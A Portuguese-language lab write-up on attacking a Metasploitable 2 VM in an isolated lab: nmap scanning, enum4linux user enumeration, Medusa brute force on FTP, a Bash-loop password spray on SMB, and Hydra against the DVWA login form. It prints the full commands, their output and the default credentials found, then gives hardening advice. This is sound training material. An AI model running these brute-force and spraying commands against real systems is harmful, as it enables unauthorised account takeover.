# Laboratório Prático — Enumeração e Testes de Autenticação (FTP, SMB e Web)

Demonstração da execução prática em ambiente de laboratório isolado, abrangendo reconhecimento de serviços com **Nmap**, enumeração de usuários com **Enum4linux** e testes de autenticação em serviços de rede e aplicação web (**DVWA**) utilizando **Medusa** e **Hydra**.

> **Aviso de escopo:** Atividade executada exclusivamente em ambiente de laboratório controlado para fins educacionais.

## Ambiente e Topologia
- **Virtualizador:** Oracle VirtualBox
- **Host atacante:** VM com Kali Linux (`10.1.1.21`) 
- **Host alvo:** VM com Metasploitable 2 (`10.1.1.22`)
- **Diretório de trabalho e wordlists:** `~/Documents`

## 1. Reconhecimento e Enumeração
### 1.1 Varredura de Portas e Serviços (Nmap)
Comando utilizado:
```bash
nmap -sV -p- -T4 10.1.1.22
```

Detalhamento:
- `-sV`: Identifica serviços e versões em execução nas portas abertas.
- `-p-`: Varre todas as portas TCP de 1 a 65535 (em vez das 1000 padrão).
- `-T4`: Define temporizador mais ágil para envio/resposta de pacotes (padrão sem especificação é `-T3`).

Saída relevante:
```text
PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         vsftpd 2.3.4
22/tcp    open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp    open  telnet      Linux telnetd
25/tcp    open  smtp        Postfix smtpd
53/tcp    open  domain      ISC BIND 9.4.2
80/tcp    open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp   open  rpcbind     2 (RPC #100000)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp   open  exec        netkit-rsh rexecd
513/tcp   open  login?
514/tcp   open  shell       Netkit rshd
1099/tcp  open  java-rmi    GNU Classpath grmiregistry
1524/tcp  open  bindshell   Metasploitable root shell
2049/tcp  open  nfs         2-4 (RPC #100003)
2121/tcp  open  ftp         ProFTPD 1.3.1
3306/tcp  open  mysql       MySQL 5.0.51a-3ubuntu5
3632/tcp  open  distccd     distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
5432/tcp  open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
5900/tcp  open  vnc         VNC (protocol 3.3)
6000/tcp  open  X11         (access denied)
6667/tcp  open  irc         UnrealIRCd
6697/tcp  open  irc         UnrealIRCd
8009/tcp  open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp  open  http        Apache Tomcat/Coyote JSP engine 1.1
8787/tcp  open  drb         Ruby DRb RMI (Ruby 1.8; path /usr/lib/ruby/1.8/drb)
33190/tcp open  mountd      1-3 (RPC #100005)
37291/tcp open  nlockmgr    1-4 (RPC #100021)
38960/tcp open  status      1 (RPC #100024)
41935/tcp open  java-rmi    GNU Classpath grmiregistry
```

Serviços em destaque identificados na varredura para os testes seguintes:
```text
PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         vsftpd 2.3.4
80/tcp    open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

### 1.2 Enumeração de Usuários (Enum4linux)
Comando utilizado:
```bash
enum4linux -U 10.1.1.22 > users.txt
```

Detalhamento:
- `-U`: Coleta a lista de usuários do sistema alvo.
- `> users.txt`: Redireciona a saída para o arquivo `users.txt`.

Usuários enumerados no alvo: 
`games`, `nobody`, `bind`, `proxy`, `syslog`, `user`, `www-data`, `root`, `news`, `postgres`, `bin`, `mail`, `distccd`, `proftpd`, `dhcp`, `daemon`, `sshd`, `man`, `lp`, `mysql`, `gnats`, `libuuid`, `backup`, `msfadmin`, `telnetd`, `sys`, `klog`, `postfix`, `service`, `list`, `irc`, `ftp`, `tomcat55`, `sync`, `uucp`

## 2. Cenário 1 — Brute Force em FTP (Porta 21)
**Criando as Wordlists:**
- Usuários (`ftp_users.txt`): `admin`, `root`, `msfadmin`, `backup`, `ftp`.
- Senhas (`ftp_passwd.txt`): `password`, `123456`, `admin`, `msfadmin`, `root123`.

**Teste negativo prévio:** Tentativa proposital com credencial inválida (`admin` / `admin`) antes do ataque.

![Teste Negativo FTP](images/ftp_tentativa_falha.png)

**Execução de Brute Force com Medusa:**

Comando utilizado:
```bash
medusa -h 10.1.1.22 -U ftp_users.txt -P ftp_passwd.txt -M ftp
```

![Brute Force com Medusa FTP](images/medusa_ftp.png)

Detalhamento:
- `-h 10.1.1.22`: Define o endereço IP do host alvo.
- `-U ftp_users.txt`: Indica o arquivo de wordlist de usuários.
- `-P ftp_passwd.txt`: Indica o arquivo de wordlist de senhas.
- `-M ftp`: Define que o módulo utilizado será o `ftp`.

Saída relevante:
```text
2026-11-04 14:03:04 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: admin (1 of 5, 0 complete) Password: password (1 of 5 complete)
2026-11-04 14:03:08 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: admin (1 of 5, 0 complete) Password: 123456 (2 of 5 complete)
2026-11-04 14:03:11 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: admin (1 of 5, 0 complete) Password: admin (3 of 5 complete)
2026-11-04 14:03:14 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: admin (1 of 5, 0 complete) Password: msfadmin (4 of 5 complete)
2026-11-04 14:03:17 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: admin (1 of 5, 0 complete) Password: root123 (5 of 5 complete)
2026-11-04 14:03:21 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: root (2 of 5, 1 complete) Password: password (1 of 5 complete)
2026-11-04 14:03:24 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: root (2 of 5, 1 complete) Password: 123456 (2 of 5 complete)
2026-11-04 14:03:27 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: root (2 of 5, 1 complete) Password: admin (3 of 5 complete)
2026-11-04 14:03:30 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: root (2 of 5, 1 complete) Password: msfadmin (4 of 5 complete)
2026-11-04 14:03:33 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: root (2 of 5, 1 complete) Password: root123 (5 of 5 complete)
2026-11-04 14:03:36 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: msfadmin (3 of 5, 2 complete) Password: password (1 of 5 complete)
2026-11-04 14:03:38 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: msfadmin (3 of 5, 2 complete) Password: 123456 (2 of 5 complete)
2026-11-04 14:03:42 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: msfadmin (3 of 5, 2 complete) Password: admin (3 of 5 complete)
2026-11-04 14:03:42 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: msfadmin (3 of 5, 2 complete) Password: msfadmin (4 of 5 complete)
2026-11-04 14:03:42 ACCOUNT FOUND: [ftp] Host: 10.1.1.22 User: msfadmin Password: msfadmin [SUCCESS]
2026-11-04 14:03:45 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: backup (4 of 5, 3 complete) Password: password (1 of 5 complete)
2026-11-04 14:03:48 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: backup (4 of 5, 3 complete) Password: 123456 (2 of 5 complete)
2026-11-04 14:03:51 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: backup (4 of 5, 3 complete) Password: admin (3 of 5 complete)
2026-11-04 14:03:54 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: backup (4 of 5, 3 complete) Password: msfadmin (4 of 5 complete)
2026-11-04 14:03:57 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: backup (4 of 5, 3 complete) Password: root123 (5 of 5 complete)
2026-11-04 14:03:57 ACCOUNT CHECK: [ftp] Host: 10.1.1.22 (1 of 1, 0 complete) User: ftp (5 of 5, 4 complete) Password: password (1 of 5 complete)
2026-11-04 14:03:57 ACCOUNT FOUND: [ftp] Host: 10.1.1.22 User: ftp Password: password [SUCCESS]
```

**Resultado:** Credenciais retornadas como válidas no log (`[SUCCESS]`): `msfadmin:msfadmin` e `ftp:password`.

**Validação pós-ataque:** Teste de acesso FTP utilizando `msfadmin` / `msfadmin`.

![Teste Positivo FTP](images/ftp_tentativa_sucesso.png)

## 3. Cenário 2 — Password Spraying em SMB (Portas 139/445)
**Criando as Wordlists:**
- Usuários (`smb_users.txt`): `admin`, `root`, `msfadmin`, `backup`, `ftp`, `user`.
- Senhas (`smb_spray_pass.txt`): `msfadmin`, `admin`, `root`.

**Teste negativo prévio:** Tentativa proposital com credencial inválida (`msfadmin` / `root`) antes do ataque.

![Teste Negativo SMB](images/smb_tentativa_falha.png)

**Limitações do Medusa:** Considerando o conceito do password spraying, a ferramenta não possui opção nativa para esta execução. Logo, foi utilizado um laço `for` em Bash para ler a wordlist de senhas e distribuir as senhas para cada usuário da wordlist de usuários.

**Execução de Password Spraying com Medusa:**

Comando utilizado:
```bash
for senha in $(cat smb_spray_pass.txt); do
	medusa -h 10.1.1.22 -U smb_users.txt -p "$senha" -M smbnt -t2
done
```

![Password Spraying For Medusa SMB](images/medusa_for_smb.png)

Detalhamento:
- `for senha in $(cat smb_spray_pass.txt); do ... done`: Percorre cada senha do arquivo `smb_spray_pass.txt` e executa o `medusa` uma senha por vez contra todos os usuários da lista.
- `-h 10.1.1.22`: Define o endereço IP do host alvo.
- `-U smb_users.txt`: Indica o arquivo de wordlist de usuários.
- `-p "$senha"`: Passa a senha da iteração atual em texto.
- `-M smbnt`: Define o módulo de autenticação SMB (`smbnt`).
- `-t2`: Define a quantidade de threads utilizadas na execução.

Saída relevante:
```text
2026-11-28 06:15:29 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: admin (1 of 6, 1 complete) Password: msfadmin (1 of 1 complete)
2026-11-28 06:15:29 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: root (2 of 6, 2 complete) Password: msfadmin (1 of 1 complete)
2026-11-28 06:15:29 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: msfadmin (3 of 6, 3 complete) Password: msfadmin (1 of 1 complete)
2026-11-28 06:15:29 ACCOUNT FOUND: [smbnt] Host: 10.1.1.22 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
2026-11-28 06:15:29 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: backup (4 of 6, 5 complete) Password: msfadmin (1 of 1 complete)
2026-11-28 06:15:29 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: ftp (5 of 6, 6 complete) Password: msfadmin (1 of 1 complete)
2026-11-28 06:15:29 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: user (6 of 6, 7 complete) Password: msfadmin (1 of 1 complete)
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: admin (1 of 6, 1 complete) Password: admin (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: root (2 of 6, 2 complete) Password: admin (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: backup (4 of 6, 3 complete) Password: admin (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: msfadmin (3 of 6, 4 complete) Password: admin (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: ftp (5 of 6, 5 complete) Password: admin (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: user (6 of 6, 6 complete) Password: admin (1 of 1 complete)
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: admin (1 of 6, 1 complete) Password: root (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: root (2 of 6, 2 complete) Password: root (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: msfadmin (3 of 6, 3 complete) Password: root (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: backup (4 of 6, 4 complete) Password: root (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: ftp (5 of 6, 5 complete) Password: root (1 of 1 complete)
2026-11-28 06:15:30 ACCOUNT CHECK: [smbnt] Host: 10.1.1.22 (1 of 1, 0 complete) User: user (6 of 6, 6 complete) Password: root (1 of 1 complete)
```

**Resultado:** Credencial válida identificada no log: `msfadmin:msfadmin` (`[SUCCESS (ADMIN$ - Access Allowed)]`).

**Validação pós-ataque:** Teste de acesso SMB utilizando `msfadmin` / `msfadmin`.

![Teste Positivo SMB](images/smb_tentativa_sucesso.png)

## 4. Cenário 3 — Ataque a Formulário Web / DVWA (Porta 80)
**Criando as Wordlists:**
- Usuários (`web_users.txt`): `root`, `msfadmin`, `backup`, `ftp`, `admin`.
- Senhas (`web_passwd.txt`): `123456`, `admin`, `msfadmin`, `root123`, `password`.

**Teste negativo prévio:** Tentativa proposital com credencial inválida (`admin` / `admin`) antes do ataque.

![Teste Negativo WEB](images/web_tentativa_falha.png)

![Teste negativo WEB2](images/web_falha_login.png)

**Inspeção HTTP:** Verificação via `F12` (`Network` / `Request`) identificando o método `POST` em `/dvwa/login.php` e os parâmetros enviados (`username`, `password` e `Login=Login`).

![Inspecionar WEB](images/web_inspetor.png)

**Limitações do Medusa:**
Inicialmente houve tentativa de Brute Force com Medusa para o acesso Web. Contudo, devido a versão utilizada, os módulos `HTTP` e `WEB-FORM` não possuem opções que atendam as especificações da página alvo.

Essa limitação resultava em falsos positivos, de forma que todo conjunto de usuário e senha retornava `SUCCESS`.

**Execução de Brute Force com Hydra:**

Comando utilizado:
```bash
hydra -L web_users.txt -P web_passwd.txt 10.1.1.22 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

![Brute Force com Hydra](images/hydra_web.png)

Detalhamento:
- `-L web_users.txt`: Indica o arquivo de lista de usuários.
- `-P web_passwd.txt`: Indica o arquivo de lista de senhas.
- `10.1.1.22`: Define o IP do host alvo.
- `http-post-form`: Define o módulo do Hydra para formulários HTTP enviados via `POST`.
- `"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"`: Especifica o caminho da página, o corpo da requisição com os marcadores `^USER^` e `^PASS^` e a string de falha (`Login failed`). 

Saída relevante:
```text
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-11-28 05:28:50
[DATA] max 16 tasks per 1 server, overall 16 tasks, 25 login tries (l:5/p:5), ~2 tries per task
[DATA] attacking http-post-form://10.1.1.22:80/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed
[80][http-post-form] host: 10.1.1.22   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-11-28 05:28:53
```

**Resultado:** Credencial isolada na saída: `admin:password` (`1 valid password found`)

**Validação pós-ataque:** Teste de acesso Web utilizando `admin` / `password`

![Teste Positivo WEB](images/web_tentativa_sucesso.png)

![Teste Positivo WEB2](images/web_sucesso_login.png)

## Resumo dos Resultados

|**Serviço / Porta**|**Ferramenta / Técnica**|**Credencial Válida**|**Validação / Observação**|
|---|---|---|---|
|FTP (`21/tcp`)|Medusa (`-M ftp`) — Brute force|`msfadmin:msfadmin`, `ftp:password`|Acesso FTP testado com `msfadmin`|
|SMB (`139/445/tcp`)|Medusa (`-M smbnt`) + laço `for` — Password spraying|`msfadmin:msfadmin`|Acesso SMB testado (`ADMIN$ - Access Allowed`)|
|Web / DVWA (`80/tcp`)|Hydra (`http-post-form`) — Brute force em `POST`|`admin:password`|Acesso Web testado em `/dvwa/login.php`|

## Recomendações de Mitigação e Hardening

- **Política de senhas e credenciais:** Eliminar senhas padrão e simples (como `password`, `admin`, `123456` e `msfadmin`), exigindo senhas fortes e exclusivas por conta/serviço.
- **Controle de tentativas e monitoramento:** Aplicar limitação de tentativas/bloqueio temporário de autenticação e monitorar logs para identificar tanto falhas repetidas em uma mesma conta quanto a mesma senha testada em múltiplas contas.
- **Redução de superfície e serviços legados:** Desativar ou restringir o acesso a serviços expostos desnecessários ou legados (como FTP e SMB na rede) por meio de firewall e segmentação.
- **Proteção de formulários web:** Adotar mecanismos antiautomação e controle de autenticação em aplicações web, além de substituir credenciais padrão antes da exposição.

## Conclusão e Aprendizados

O laboratório evidenciou como a combinação de reconhecimento de serviços (`nmap`), enumeração de contas (`enum4linux`) e credenciais fracas ou padrão permite comprometer serviços de rede (FTP e SMB) e aplicações web (DVWA). 

Também mostrou na prática a necessidade de adaptar a abordagem às ferramentas utilizadas: no SMB, o uso de um laço `for` em Bash com `-p` permitiu aplicar o _password spraying_ (uma senha por vez em múltiplos usuários), enquanto na aplicação web a limitação dos módulos do Medusa frente ao formulário exigiu a transição para o Hydra com `http-post-form` após inspeção prévia da requisição `POST`.
